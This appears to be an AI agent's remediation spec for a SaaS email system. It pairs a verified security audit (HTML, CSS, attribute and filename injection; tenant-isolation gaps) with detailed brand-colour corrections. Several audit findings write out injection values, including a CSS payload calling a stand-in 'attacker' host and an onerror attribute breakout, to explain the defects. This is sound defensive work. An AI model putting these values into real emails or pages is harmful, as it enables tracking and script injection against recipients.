All audit line citations verified against source. Confirmed independently: the seeder is an **upsert, not seed-if-empty** (`MessageTemplateSeeder.cs:29-91` diff-syncs Body/Subject/DesignVariables), `GetPendingEmailsDueAsync` has **no** `IgnoreQueryFilters` (`SentEmailLogRepository.cs:78-91`), no `SendBulkEmailCommandValidator` exists, and the lead handlers have **zero** `HtmlEncode` while their siblings do (`AssignLeadCommandHandler.cs:221`).

---

# SCRIPE EMAIL SYSTEM — REMEDIATION SPEC
**Authority:** `DESIGN.md` (Relay vNext) · `AGENTS.md` · `CLAUDE.md` §10 P0 rule, §18 commit rules
**Status:** Ready for implementation-agent dispatch. No files edited by this spec.

---

## A. EXECUTIVE SUMMARY

1. **Every branded email SCRIPE sends renders a broken logo.** `ScripeEmailTheme.cs:567-570` builds `{base}/app-logo.png`; the frontend `public/` root contains only `brand/ fonts/ manifest.json offline.html sw.js` — verified by directory listing. DESIGN.md:614 documents the deletion. Prod resolves to `https://admin.scripe.org/app-logo.png` → 404, inside a 72×72 chip with a hardcoded `#0E0E1C` plate on a white panel. **One-line fix, ships today.**

2. **Anonymous, unauthenticated HTML injection into outbound email.** `UpdateLeadStatusCommandHandler.cs` (15 sites) and `GetLeadStatusEmailPreviewQuery.cs` (14 sites) interpolate `lead.CompanyName` / `lead.ContactName` — sourced from the public `AllowAnonymous` contact-sales form — into email HTML with no encoding. `SubmitContactSalesLeadCommandValidator.cs:8-11` explicitly claims *"The email builders already HtmlEncode every field."* **That claim is false for these two files** (verified: no `HtmlEncode`, no `System.Net` import; siblings `AssignLeadCommandHandler.cs:221` and `SubmitContactSalesLeadCommandHandler.cs:350` both have the helper). Primitive delivered: attacker-authored HTML mailed from SCRIPE's Sales sender under SCRIPE's SPF/DKIM, to an attacker-chosen address, with attacker-controlled inbox preheader.

3. **Admin-composed email has never been delivered.** `EmailProcessingJob.cs:30-33` opens a bare DI scope → no `HttpContext` → `ICurrentUser.TenantId` is null → `BaseDbContext`'s global filter collapses `GetPendingEmailsDueAsync` to `TenantId IS NULL`, and there is **no** `IgnoreQueryFilters()` in the source path (verified; only compiled binaries matched). `SendManualEmailCommand.cs:135-139` *requires* a non-null tenant. Every queued tenant email sits `Pending` forever. The codebase already documents and fixes this exact trap at `SoftDeleteCleanupJob.cs:154-165`.

4. **`ScripeEmailTheme.cs` is the single largest surviving concentration of retired identity in the product** — six banned brand constants (`#A855F7`, `#8B5CF6`, `#6D28D9`, `#7C3AED`, `#4F46E5`, `#3B82F6`), two retired Aurora/CTA gradients, a purple-tinted neutral ramp, purple glow shadow, a banned side-stripe, an invented ◆ brand mark, and four semantic ramps that match none of §11. Signal Lime `#C6FF00` appears **zero** times.

5. **The theme rebase reaches 100% of lifecycle email — the seeder rebase reaches none of it.** Verified at `SmtpEmailSender.cs:158-259`: auth/OTP/reset/trial email comes from a hardcoded C# switch whose builders call `Page`/`CodeBox`/`P`/`Strong` from `ScripeEmailTheme`. The 20 seeded DB templates use a disjoint key namespace and are reachable only from admin manual/bulk send. **Sequence accordingly: theme first, seeder second, and never mistake one for the other.**

6. **The seeder is an upsert, not seed-if-empty** — contrary to its own name and XML doc. `MessageTemplateSeeder.cs:29-91` diff-syncs on every boot. Good news: the redesign self-propagates to global templates. Bad news: `.Where(t => t.TenantId == null)` at `:32` means **tenant-cloned templates keep the retired violet forever**, and every admin customization of a global template is silently reverted on redesign day.

7. **Three mutually inconsistent email identities ship today**: the retired-violet `ScripeEmailTheme`; a Tailwind slate/emerald document in `AssignEditionCommandHandler.cs:576-627`; and a white-label path in `UserSubscriptionPaymentEmailHandler.cs` whose SCRIPE-supplied defaults are `#6366F1`/`#8B5CF6` — both §21-retired.

8. **The CTA is structurally broken in Outlook and will be unreadable in Lime.** `ScripeEmailTheme.cs:398` puts padding on an `inline-block <a>` (Word drops both; the `<td>` has zero padding) and hardcodes `color:#FFFFFF` — which against a Lime fill measures **1.19:1**. §2.1 is absolute: on a Lime fill the foreground is always Ink.

---

## B. SECURITY FINDINGS (verified only)

Refuted/overstated claims from the raw audit are excluded. Severity reflects reachability *today*, with the "armed by" column noting which fix makes a latent finding live.

| Sev | File:line | Defect | Fix |
|---|---|---|---|
| **P0** | `UpdateLeadStatusCommandHandler.cs:194,196,198,207,214,216,233,235,247,254,257,273,275,276` + `:174` | `lead.CompanyName`/`ContactName` from the public `AllowAnonymous` contact-sales form interpolated raw into email HTML, subject and preheader; also persisted raw to `LeadCommunicationLog.BodyHtml:130` | Add `private static string Html(string?) => WebUtility.HtmlEncode(value ?? "") ?? "";` (copy `AssignLeadCommandHandler.cs:220-221`) and wrap all 15 sites |
| **P0** | `UpdateLeadStatusCommandHandler.cs:162-169` | `isFullHtml` substring test (`<html`/`<body`/`</style>`) emails the admin-supplied body **completely verbatim** — no `Page()` shell, no sanitizer. Sibling `SendLeadEmailCommandHandler.cs:81` correctly calls `EmailHtmlSanitizer.Sanitize` | Delete the bypass; route `EmailBodyOverride` through the sanitizer, always wrap in `Page()` |
| **P0** | `GetLeadStatusEmailPreviewQuery.cs:109,111,115,134,137,154,156,158,175,177,179,197,199,201,202` | Same public-source values, unencoded, returned across the API boundary as a field *named and documented* as HTML (`:28-29`). Currently defanged only incidentally by `LeadDetailDrawer.tsx:177` `htmlToPlainText()`; the repo already has three `srcDoc` preview components a developer would reach for | Encode in the shared builder (see WP-L); rename the contract field `BodyFragmentHtml` |
| **P0** | `UserSubscriptionPaymentEmailHandler.cs:192` | Attribute breakout: `<img src="{logoUrl}" alt="{brandName}">` — both unvalidated `string?` on `TenantInfoDto` (`ITenantInfoResolver.cs:51-57`). `x" onerror="…` escapes; `javascript:`/`data:text/html` pass | `HtmlEncode` both; validate `logoUrl` against an `https://`-only allowlist |
| **P0** | `UserSubscriptionPaymentEmailHandler.cs:203,215,221,253` | CSS injection: `primaryColor`/`secondaryColor` never validated as hex. `red; background-image:url(https://attacker/track?u=` is a tracking/exfil primitive aimed at the tenant's own end users | Validate `^#(?:[0-9a-fA-F]{3}\|[0-9a-fA-F]{6})$`, fall back to default on failure |
| **P0** | `UserSubscriptionPaymentEmailHandler.cs:149` | `new EmailAttachment($"{brandName}-Receipt-{receiptNumber}.pdf", …)` — unsanitized into a filename: path separators, newlines (MIME `Content-Disposition` header injection), double-extension | Strip `[^A-Za-z0-9 _-]` from `brandName` before use |
| **P1** | `EmailProcessingJob.cs:30-33` → `SentEmailLogRepository.cs:78-91` and `:29`; `MessageRetryJob.cs:44` | No `IgnoreQueryFilters()`; background scope resolves `TenantId` null (`CurrentUserService.cs:68-81`) → filter (`BaseDbContext.cs:324-327`) collapses to `TenantId IS NULL`. **All tenant-queued email never sends.** | Add `.IgnoreQueryFilters()` to both fetches, per the documented pattern at `SoftDeleteCleanupJob.cs:154-165` |
| **P1** | `SendBulkEmailCommand.cs:73-83,131-151`; **no `SendBulkEmailCommandValidator.cs` exists** (verified by directory listing) | No quota (manual path enforces `Communication.ManualEmails.MaxPerDay` at `SendManualEmailCommand.cs:141-163`), no `Body` length cap, no per-address format check. 100 req/min × 500 recipients × full `Body` copy per row = GB/min of `SentEmailLog`. Armed by P1-A: `SmtpEmailSender.cs:92` `message.To.Add(recipient)` parses a **comma-separated list**, so one "recipient" fans out to N while the log records one string | Add the validator (per-address `EmailAddress()`, reject `,`, `Body.MaximumLength(100_000)`, `≤500`); mirror the quota block against `Communication.BulkEmails.MaxPerDay` |
| **P1** | `MiddlewarePipeline.cs:146-177` | Authenticates (`:158`) then serves the entire `FileHost` tree via `UseStaticFiles` — no ownership/tenant/scheme check. **Filename entropy does not protect it**: avatars are `{admin.Username}.webp` (`ImageService.cs:128` ← `UpdateAdminAvatarCommandHandler.cs:64`), fully predictable, contradicting that file's own comment at `:78-81` | Restrict the static branch to genuinely public schemes; route `profile-image`/`document`/`pdf`/`email-attachments` through `DownloadsController`/`CanAccessFileQuery` |
| **P1** | `SearchRecipientsQuery.cs:46` → `AdminRepository.cs:562-574` | Relies solely on the global filter, whose `TenantId == null` branch is *exactly* the platform-super-admin predicate (`Admin.cs:38-46`). `AsNoTracking()` keeps filters (`Repository.cs:176-179`). Any tenant admin with `emails.view` harvests super-admin `Username`+`Email` (`EmailQueryContracts.cs:33`) — then phishes them from the composer on the same screen | Add explicit `a.TenantId == _currentUser.TenantId`; never let PII depend on a filter documented as "visible to all" (`BaseDbContext.cs:271`) |
| **P2** | `SendManualEmailCommand.cs:243-246` → `EmailJobProcessor.cs:142-152` → `FileService.cs:352-393` | Raw `List<string>` attachment paths; `LoadFileAsync` enforces only the FileHost-root escape guard, no tenant/scheme/ownership check. **Not reachable today** (sink only runs for null-tenant rows and no writer produces one carrying `Attachments`) — **armed the moment P1-A lands** | Validate each entry against the `/api/files/email-attachments/` prefix; resolve through the `MediaFile` record from `UploadEmailAttachmentCommand.cs:50-60`, scoped to the log's `TenantId` |
| **P2** | `SendBulkEmailCommand.cs:136` | `TenantId = _currentUser.TenantId` with no guard (manual path rejects null at `:135-139`). Write requires a platform admin (`FeatureCheckBehavior.cs:56-73` blocks everyone else), but the **read** is confirmed: any tenant admin with `emails.view` gets `To`/`Cc`/`Bcc` and full HTML `Body` (`EmailQueryContracts.cs:17`, mapper `:69`) | Copy the null-tenant guard from `SendManualEmailCommand.cs:135-139` |
| **P2** | `FileService.cs:245` vs `:359-363` | Upload returns `/api/files/email-attachments/{name}`; `LoadFileAsync` strips only a `files/` prefix → resolves to `FileHost/api/files/…` → not found. **Legitimate attachments silently drop while hand-crafted paths resolve** | Resolve via `GetAbsolutePath` (`:289-320`), keeping the `:374-387` root guard |
| **P2** | `EmailHtmlSanitizer.cs:18-25,51-56,59-64` | Regex blocklist: `\s+on\w+\s*=` misses `<img/onerror=…>`; the `javascript:` strip requires a quoted value. Non-exploitable today only because all four previews use `sandbox="allow-same-origin"` without `allow-scripts` | Replace with an allow-list sanitizer (Ganss.Xss). Do not leave a sandbox attribute as the only control |
| **P2** | `EmailsController.cs:40`, `FileService.cs:104,563-564,493` | `.svg` accepted, magic-byte validation explicitly skipped, `SanitizeSvgContent` has **zero callers**, served as `image/svg+xml` (`MiddlewarePipeline.cs:131`). Saved only by API-origin CSP | Drop `svg` from the email-image allowlist, or call `SanitizeSvgContent` from `SaveFileAsync` |
| **P2** | `appsettings.local.json:378` | Live Gmail app password cleartext (`"Mode":"Prod"`, `admin-seif@scripe.org`). **Verified never committed**: untracked, `.gitignore:31-39`, `git log --all -S` empty; never logged, never in a DTO | Rotate the app password; move to user-secrets/env as `appsettings.Development.json:3` already signals |
| **P2** | `MessageRetryJob.cs:60-61,85` and `:74` | Recipient PII logged at Information/Error. `:74` uses the 4-arg `SendEmailAsync` → retries drop Cc/Bcc/attachments and replay `log.Body` verbatim up to 3× — redelivering a consumed one-time link | Hash/drop `log.To`; use the 7-arg overload; skip retry for one-time-token templates |
| **P2** | `SmtpEmailSender.cs:79` ← `EmailSettings.cs:38`; `DependencyInjection.cs:64-71` | `EnableSsl` configurable off with no production guard | Startup validation: `Mode=="Prod"` ⇒ `EnableSsl==true` |
| **P2** | `ChannelConfiguration.cs:15` | Comment says "Encrypted config settings"; `ChannelConfigurationConfiguration.cs:9-17` applies no converter. Zero consumers today | Fix the comment or add the converter **before** the first provider credential lands |

**Explicitly checked and clean:** no SSRF anywhere in the send path (no `HttpClient`; `_logoUrl` is config-only at `SmtpEmailSender.cs:32`); no certificate-validation bypass repo-wide; SMTP password appears in exactly one expression; upload filename traversal correctly blocked (`SanitizeFileName:433-460`); `LoadFileAsync`'s root-escape guard is sound; CRLF header injection is framework-mitigated by `System.Net.Mail`.

---

## C. BRAND / DESIGN VIOLATIONS

### C.1 `Core.Application/Emails/ScripeEmailTheme.cs` — the root file

**Brand accents — DELETE ALL SIX.** Verified zero external consumers: a scan of all 16 consumer files for `Purple|Violet|VioletSoft|VioletDeep|VioletSolid|Indigo|Blue|BrandGradient` returns nothing. Consumers reference only `TextBody` (6×), `FontStack` (5×), `TextPrimary` (4×).

| Line | Current | Rule | Required |
|---|---|---|---|
| 55 | `Purple = "#A855F7"` | §21 retired verbatim | DELETE |
| 56 | `Violet = "#8B5CF6"` | §20 violet as brand | DELETE |
| 57 | `VioletDeep = "#6D28D9"` | §20 | DELETE |
| 58 | `VioletSolid = "#7C3AED"` | §21 retired verbatim | DELETE |
| 59 | `Indigo = "#4F46E5"` | §20 indigo as brand | DELETE |
| 60 | `Blue = "#3B82F6"` | §20; also does Info duty at `:111` | DELETE as brand; Info duty → §11 token |
| 66-67 | `BrandGradient` = 4 retired stops | §21 old CTA gradients | DELETE (public, unused externally) |
| 69-70 | `BarGradient` = same 4 stops | §21 old Aurora page gradients | DELETE |

**Light ramp (what Outlook desktop always renders):**

| Line | Const | Current | Required (light-exception class only) |
|---|---|---|---|
| 31 | `PageBg` | `#F4F2F7` | `#F7F8F5` Light Canvas |
| 32 | `PanelBg` | `#FFFFFF` | `#FFFFFF` (already correct) |
| 33 | `PanelBorder` | `#E8E0F0` | `#D5D9D3` |
| 34 | `CardBg` | `#F9F7FC` | `#EEF0EB` Light Subtle |
| 35 | `CardBorder` | `#E2DAF0` | `#D5D9D3` |
| 36 | `TextPrimary` | `#1A1035` | `#0D0D0E` Ink — **keep the name** (4 external refs) |
| 37 | `TextBody` | `#4A4260` | `#4B504C` — **keep the name** (6 external refs) |
| 38 | `TextMuted` | `#8E86A5` | `#4B504C` |
| 39 | `TextFaint` | `#B8B0CC` | `#6F756F` — **not** `#AEB4AD` (≈2.1:1 on Light Canvas, fails §10's 4.5:1 for the copyright line) |
| 40 | `VioletSoft` | `#6D28D9` | rename `AccentText` = `#4C6200` |

**Dark ramp (becomes the inline default under D1):**

| Line | Const | Current | Required |
|---|---|---|---|
| 43 | `DarkPageBg` | `#05050C` | `#050506` Void |
| 44 | `DarkPanelBg` | `#0E0E1C` | `#0D0D0E` Ink |
| 45 | `DarkPanelBorder` | `#232342` | `#2C3033` |
| 46 | `DarkCardBg` | `#15152B` | `#151719` Carbon |
| 47 | `DarkCardBorder` | `#2B2B4D` | `#3F4347` Graphite |
| 48 | `DarkTextPrimary` | `#F2F2FB` | `#F7F8F5` |
| 49 | `DarkTextBody` | `#C3C3DC` | `#B9BDB8` |
| 50 | `DarkTextMuted` | `#7E7EA3` | `#B9BDB8` |
| 51 | `DarkTextFaint` | `#55557A` | `#8C918D` |
| 52 | `DarkVioletSoft` | `#C4B5FD` | rename `DarkAccentText` = `#C6FF00` (legal as text on dark, §2.1) |
| 208 | *no constant* — `#E8E8F8` inline | purple-tinted white | `#F7F8F5`, backed by a constant |

**Semantic tones (§11) — structure at `:84-124` is correct, values are wrong:**

| Tone | Line | Current (solid/text/bg/border) | Dark override | Required dark | Required light |
|---|---|---|---|---|---|
| Success | 89-95 | `#10B981`/`#065F46`/`#E6F4EA`/`#A7F3D0` | 232-238 | `#61D49A` | `#16784A` |
| Warning | 96-102 | `#F59E0B`/`#92400E`/`#FEF3C7`/`#FDE68A` | 240-246 | `#F2C94C` | `#765700` |
| Danger | 103-109 | `#EF4444`/`#991B1B`/`#FEE2E2`/`#FCA5A5` | 248-254 | `#FF6B6B` | `#B4232A` |
| Info | 110-116 | `#3B82F6`/`#1E40AF`/`#EFF6FF`/`#BFDBFE` | 256-262 | `#7DD3FC` | `#0B5D85` |
| Brand | 117-123 | `#7C3AED`/`#6D28D9`/`#F5F3FF`/`#DDD6FE` | 264-270 | fill `#C6FF00` + fg `#0D0D0E` | text `#4C6200` |

**Structural violations:**

| Line | Defect | Rule |
|---|---|---|
| 157 | `background-color:{DarkPanelBg}` — dark plate on a white panel; `box-shadow:0 4px 12px rgba(26,16,53,.06)` — **purple-tinted shadow** | §9 elevation is neutral; §20 purple glow |
| 162 | `&#9670;` (◆) in `{Violet}` as an invented brand mark; no `aria-hidden` | §1.1 forbids inventing a similar symbol |
| 334 | Accent bar `bgcolor="{VioletSolid}"` + `background-image:{BarGradient}` | §21 old Aurora gradient |
| 384 | `Em()` → `color:{VioletSoft}` — violet as text on light | §2.1 / §20 |
| 397-398 | Gradient fill + **`color:#FFFFFF` hardcoded** (1.19:1 on Lime); padding on `inline-block <a>` | §2.1 Lime rule; §14 |
| 410-411 | `CodeBox` violet border **and** violet digits | §2.1; §6 "light an edge *or* a fill, not both" |
| 422 | `Card` heading `color:{Violet}`, 12px uppercase `letter-spacing:1.5px` | §20 violet-as-text **and** "tiny uppercase eyebrows on every section" |
| 444 | `Row` highlight `color:{VioletSoft}` | §2.1 |
| **459, 464** | **`{side}:4px solid {solid}` side stripe on `Callout`** | **§20 + §8 "No left-stripe/side-stripe decoration on cards" — remove, do not recolor** |
| 234,242,250,258,266 | Dark overrides use `border:` **shorthand**, wiping the side stripe → component is structurally different in light vs dark | consequence of the above; fixed by removal |
| 487 | `LinkFallback` anchor `color:{Violet}`, **and carries no `scripe-*` class** so it stays `#8B5CF6` in dark too | §2.1 |
| 507 | `Steps` chip: `bgcolor={VioletSolid}` + `{BrandGradient}` + `color:#FFFFFF` | §21 gradient; §2.1 |
| 330/410/426/397/546/464/475 | Radii 18/14/14/12/12/10/20 — off the §8 ladder and mutually inconsistent | §8: 6/8/12/16/22 |
| 15-27 | XML doc **advertises the retired identity as the spec** ("Neon violet → indigo → electric-blue gradient (#A855F7 → #7C3AED → #4F46E5 → #3B82F6)") | must be rewritten, not just recolored |
| 417 | Doc says "**Glassy** card" (markup is actually flat) | §14 flat matte; stale Aurora language |
| 534 | `var width = 100 / Math.Max(metrics.Length,1)` — **integer division**: 3 tiles → 99%, 7 → 98% | correctness |
| 339 | h1 uses solid `{TextPrimary}` | **COMPLIANT** — the one thing to preserve verbatim |

### C.2 `Communication.Infrastructure/Persistence/Seeding/MessageTemplateSeeder.cs`

| Line | Current | Required |
|---|---|---|
| 97, 100 | `"primaryColor":"#7C3AED"` | `"#C6FF00"` **plus a new `"primaryForeground":"#0D0D0E"` key** (§2.1 has no white-on-Lime) |
| 97, 100 | `"secondaryColor":"#3B82F6"` | `#3F4347` Graphite |
| 97, 100 | `"backgroundColor":"#05050C"` | `#050506` Void |
| 97, 100 | `"textColor":"#F2F2FB"` | `#F7F8F5` |
| 97, 100 | `"borderRadius":"14"` | `16` (§8 lg) |
| 269, 277 | `system-notification` builds its paragraph as raw inline HTML with **no `scripe-text-body` class** — the only paragraph in 20 templates that misses the dark-mode hook; renders `#4A4260` on a `#15152B` card | route through `P()` |
| 11-18 | Doc claims "Seed-once strategy: only seeds if the table is empty" and describes the violet identity | both false; rewrite |
| 22 | Method named `SeedIfEmptyAsync` but body `:29-91` is an upsert | rename `SyncAsync` |
| — | `DesignVariables` is **inert**: persisted, returned by queries, validated, cloned — but neither `TemplateRenderer` nor `SmtpEmailSender` reads it | either wire it or document it as editor-only metadata |

### C.3 `Entitlements.Application/Commands/Subscriptions/AssignEdition/AssignEditionCommandHandler.cs:576-627`

A **third** palette — Tailwind slate/emerald, bypassing the theme entirely (no `using Core.Application.Emails`).

| Line | Current | Required |
|---|---|---|
| 588 | `background:#0f172a` | `#050506` |
| 590 | `linear-gradient(135deg,#10b981,#059669,#047857)` header | flat surface; brand signal is Lime, and emerald is not a SCRIPE color (§2.2, §11) |
| 591 | `color:#ffffff` on the fill | `#0D0D0E` (§2.1) |
| 592, 207-equiv | `rgba(255,255,255,0.9)` | §20 string-concatenated alpha → token |
| **601** | `border-left:4px solid #10b981` | **§20/§8 side-stripe ban — remove** |
| 594,620 | `#e5e7eb` | `#2C3033` (dark) / `#D5D9D3` (light) |
| 595,610 | `#374151` | `#B9BDB8` / `#4B504C` |
| 603,616 | `#6b7280` | `#8C918D` / `#6F756F` |
| 606,609 | `#111827` | `#0D0D0E` Ink |
| 620 | `#f8fafc` | `#151719` / `#EEF0EB` |
| 621 | `#9ca3af` | `#8C918D` / `#6F756F` |
| 586 | `lang="en"` hardcoded, no `dir` | §18 — and `ILocalizer _l` is **already injected** (`:29,:71`) and ignored for email |
| — | No logo, no CTA at all | add both |

### C.4 `Entitlements.Application/EventHandlers/UserSubscriptionPaymentEmailHandler.cs`

**Read `:19-23` before judging.** This is white-label output to a tenant's end user who has never heard of SCRIPE. §5 assigns tenant color the *tenant-context* duty — **applying Signal Lime here would be wrong.** DESIGN.md governs the SCRIPE-supplied fallback, the neutral ramp, and the banned structural patterns only.

| Line | Current | Required |
|---|---|---|
| **31** | `DefaultPrimary = "#6366F1"` | **§21 retired indigo** — this is the SCRIPE-supplied default → `#C6FF00` with `#0D0D0E` foreground |
| **32** | `DefaultSecondary = "#8B5CF6"` | **§20 violet** → `#3F4347` |
| 33-38 | Tailwind gray ramp + `SuccessGreen #059669` | §3 neutrals + §11 `#16784A` |
| 199 | `background:#f1f5f9` | `#F7F8F5` |
| 206, 253 | `color:#ffffff` on an arbitrary tenant fill, no contrast computation | luminance-based Ink-vs-White pick (§10 ≥4.5:1); a tenant picking `#FFFF00` gets white-on-yellow today |
| 205, 207 | `rgba(255,255,255,0.18/0.85)` | §20 string-concatenated alpha |
| 221 | 12px `text-transform:uppercase; letter-spacing:1px` eyebrow | §20 |
| 236-244, 259-260 | `#f0fdf4`/`#bbf7d0`/`#166534`/`#eff6ff`/`#1e40af` — **not** tenant-branded | §11 `#16784A`, `#0B5D85` |
| 197 | `lang="en"`, no `dir`; PDF has no RTL direction and no Arabic-capable font (`:287-457`) | §18 — this is the population *most* likely to be Arabic-speaking |

### C.5 Other backend producers

| File:line | Current | Required |
|---|---|---|
| `UpdateLeadStatusCommandHandler.cs:196,214,233,254,273` etc. | raw `<p style="margin:0 0 16px 0;">` and bare `<strong>` — bypass `P()`/`Strong()`, losing the `scripe-text-body`/`scripe-strong` dark-mode class hooks → **dark-on-dark, unreadable in dark clients** | `P()` / `Strong()` |
| `UpdateLeadStatusCommandHandler.cs:176,207,226,247,266,282` | `rtl: false` passed **explicitly** (not defaulted) at all six `Page()` calls | resolved lead locale |
| `GetLeadStatusEmailPreviewQuery.cs:111-207` | same raw-`<p>`/`<strong>` pattern | same |
| `GetLeadStatusEmailPreviewQuery.cs:4,7` | imports `Core.Application.Emails` and `using static ScripeEmailTheme` and calls **zero** members — both usings dead; admin previews an unstyled fragment that does not resemble what the lead receives | return the `Page()`-wrapped document |
| `StripeWebhookHelper.cs:474-479` | raw `<ul style="…{TextBody}">` / `<strong style="color:{TextPrimary};">` | `P()`/`Strong()` |
| `StripeEventSubHandlers.cs:694-697` | hand-built `<table>` duplicating `Rows`/`Row` — drifts on padding (`4px 0` vs `9px 0`), no hairline, no RTL swap | `Rows(Row(...), Row(...))` |
| `SendManualEmailCommand.cs:216`, `SendBulkEmailCommand.cs:117` | `border-top:1px solid #e2e8f0` signature divider | `#2C3033` (dark) |

### C.6 Frontend admin email UI

| File:line | Current | Required |
|---|---|---|
| **`DesignVariablesPanel.tsx:272`** | `className="…text-white"` on a default `<Button>` = **white on a Lime fill** | `text-nx-on-fill` (Ink) — §2.1 |
| `DesignVariablesPanel.tsx:252` | `color:"var(--nx-on-fill)"` over an arbitrary user `primaryColor` — a token whose contract is "foreground for *our* Lime" borrowed for someone else's color | compute foreground from the chosen color's luminance |
| **`DesignVariablesPanel.tsx:43-46`** | `DEFAULT_DESIGN` = `#3b82f6` / `#3F4347` / `#ffffff` / `#1f2937`. Spread **under** stored records at `useTemplateFormViewModel.ts:176,180` and re-serialized unconditionally at `:249` → **opening and saving any pre-existing template silently stamps `#3b82f6` into its DesignJson** | `primaryColor:#C6FF00`, `primaryForeground:#0D0D0E`, `textColor:#0D0D0E`, `secondaryColor` from a token not a literal; and stop backfilling on load |
| `EmailPreviewDialog.tsx:269`, `HistorySection.tsx:114`, `PreviewDialog.tsx:168`, `TemplateLivePreview.tsx:66` | **No `dir`, no `lang` in any of the four preview `srcDoc` documents** — while `MessageTemplate.language` is a first-class field offering `en`/`العربية` (`useTemplateFormViewModel.ts:341-343`). Arabic templates always preview LTR | `<html dir="rtl" lang="ar">` driven off `form.language` |
| same four | Light-only, hardcoded, no toggle, rationale comment claims *"HTML email always renders on a light canvas"* — factually wrong, and the backend ships a full dark block (`ScripeEmailTheme.cs:183-271`) the preview can never show | add a theme toggle matching the shipped canvas |
| `TemplateFormView.tsx:343` | `TemplateLivePreviewProps` accepts only `body`/`subject` — the Design tab and Preview tab are siblings and the preview ignores every design variable | pass `designVariables` |
| `MessageTemplatesView.tsx:24-29` | Category taxonomy painted with semantic tokens; `security→destructive` reads as "this template FAILED"; `marketing` and `notification` are **byte-identical** | neutral chips (§11: status hues mean status) |
| `AttachmentUploader.tsx:54-62`, `SchedulePicker.tsx:92-104,313-315`, `VariablePicker.tsx:88-107`, `ComposeSection.tsx:87,163,166` | same semantic-as-taxonomy misuse; `pdf→destructive`; brand Lime as an info banner | neutral / correct semantics |
| `HistorySection.tsx:361,372`, `EmailHtmlBlockView.tsx:114`, `TemplateLivePreview.tsx:116` | `bg-*` overrides on `<Button>`; a destructive cancel hand-rolled from `ghost`; a `shadow-nx-sm` on a Button (contradicts `button.tsx:26-28` "No variant casts a drop shadow") | `variant="destructive"`; drop the shadow |
| `EditorToolbar.tsx:70,75,91`, `ColorPickerField.tsx:41-43` | `#7C3AED`, `#0891B2`, `#DDD6FE`, `#6366f1`, `#a855f7` as **document-content swatches**. §21 does not strictly bite (user-applied content, must survive as literal sRGB) — but it keeps the retired brand one click from every template | rename/replace with non-legacy hues |
| ~30 sites across `ComposeSection`/`SchedulePicker`/`DesignVariablesPanel`/`PlaceholderSchemaBuilder`/`TemplateFormView`/`NotificationSenderView` | `<Label>` with no `htmlFor` and no `id` on the control — fields are anonymous to assistive tech. The correct pattern already exists in the same file at `TemplateFormView.tsx:356,369` | pair `htmlFor`/`id` |
| `SchedulePicker.tsx:129-146` | three bare `<button>`s as a radio group; selection conveyed by color alone | `role="radiogroup"`/`role="radio"`+`aria-checked` — §10 |
| `EmailHtmlBlockView.tsx:109-120` | delete button mounted only on `hovered\|\|selected`, no `focus-within` arm → keyboard-unreachable. Correct pattern at `AttachmentUploader.tsx:226` | `group-focus-within:opacity-100` |

**Frontend clean, for the record:** zero physical-direction classes (`ml-/pl-/text-left/…`) in the whole communication module; 290/290 EN↔AR key parity with zero untranslated values; no gradient heading text; no glassmorphism; no side-stripes; no `z-[9999]`; no `isDark ?` ternaries; `text-nx-accent` correctly resolves to `#4C6200` on light.

---

## D. THE NEW EMAIL DESIGN SYSTEM

### D.0 Decisions of record

**D1 — Single dark canvas, expressed 100% inline. Ship no light-mode media query.**

Rationale (this reverses the current architecture, so the reasoning is load-bearing):
- **Signal Lime has no legal light-surface text expression.** §2.1 forbids Lime as text on light; the compliant substitute `#4C6200` reads olive, not brand. On dark, Lime is the identity at 16.4:1. A light-default email cannot express SCRIPE's brand.
- **Client auto-transforms are one-directional (light → dark).** Gmail — *all* platforms, no `prefers-color-scheme` support, no `[data-*]` hook — applies its own contrast transform to light designs, producing a third rendering that is neither of your two themes. It is largely a no-op on already-dark mail. A dark-default email is *more* stable across the uncontrollable tier.
- **Halves the QA matrix** (one outcome per template instead of three) and deletes the ~2.0KB `@media` block from every message.
- **Removes the logo-plate hack**: on an Ink canvas the transparent PNG needs no `background-color` chip.

**D1-EXCEPTION — invoices, receipts, and any print-intended email stay LIGHT canvas.** Most clients print with backgrounds off, so a dark invoice prints as lime-on-white at 1.19:1, i.e. blank. `Page()` therefore takes a `canvas` parameter; the light token set below is the exception class, not dead code.

**D2 — Do NOT invent a dimmed lime.** The client-reality analysis proposed `#A8D900` ("LimeDim") to cut glare on large fills. **Rejected:** DESIGN.md §2.1 defines exactly one Signal Lime, and §20 bans hardcoded off-palette brand hex. Control glare through the **area budget** (D.7), not a new brand value.

**D3 — Add a `Foreground` field to the tone tuple.** This is what makes §2.1 structurally enforceable instead of a convention, and it is why `#FFFFFF` at `:398` and `:507` can never regress. Foreground is Ink for every tone on the dark canvas (all §11 dark values are bright); it is White for the light-canvas semantic fills (all §11 light values are dark). Never hardcode either at a call site.

**D4 — Signature stability.** Keep the names `TextPrimary`, `TextBody`, `FontStack` — they are the only three constants referenced externally (4/6/5 times across 16 files). Every other change in D is internal or an added *optional* parameter, so **zero consumer files need editing for the theme rebase.**

### D.1 Color tokens

```csharp
// ── DARK canvas (default; emitted inline on every element) ──
public const string Canvas      = "#050506"; // Void      — body + outer table bgcolor
public const string Surface     = "#0D0D0E"; // Ink       — 600px panel
public const string Raised      = "#151719"; // Carbon    — Card, CodeBox, Callout, Metric tile
public const string Subtle      = "#1D2022";
public const string Edge        = "#2C3033"; // hairlines, Row rules
public const string EdgeStrong  = "#3F4347"; // Graphite  — card borders, accent hairline bar
public const string TextPrimary = "#F7F8F5"; // NAME LOCKED (4 external refs)
public const string TextBody    = "#B9BDB8"; // NAME LOCKED (6 external refs)
public const string TextMuted   = "#B9BDB8";
public const string TextFaint   = "#8C918D";
public const string Accent      = "#C6FF00"; // Signal Lime — fill AND text-on-dark
public const string OnAccent    = "#0D0D0E"; // Ink — the ONLY legal foreground on a Lime fill

// ── Flat Lime tints over Ink (email cannot use alpha: Outlook ignores rgba on bgcolor).
//    Derived once, here, as named constants — satisfies §20's ban on string-concatenated alpha. ──
public const string AccentWash  = "#232A0C"; // Lime 12% over Ink — Callout/Badge fill
public const string AccentEdge  = "#45560A"; // Lime 30% over Ink — accent hairline

// ── LIGHT canvas (D1-EXCEPTION: invoices / receipts / print) ──
public const string LCanvas     = "#F7F8F5";
public const string LSurface    = "#FFFFFF";
public const string LRaised     = "#EEF0EB";
public const string LEdge       = "#D5D9D3";
public const string LEdgeStrong = "#AEB4AD";
public const string LTextPrimary= "#0D0D0E";
public const string LTextBody   = "#4B504C";
public const string LTextFaint  = "#6F756F";  // NOT #AEB4AD — that is ~2.1:1, fails §10
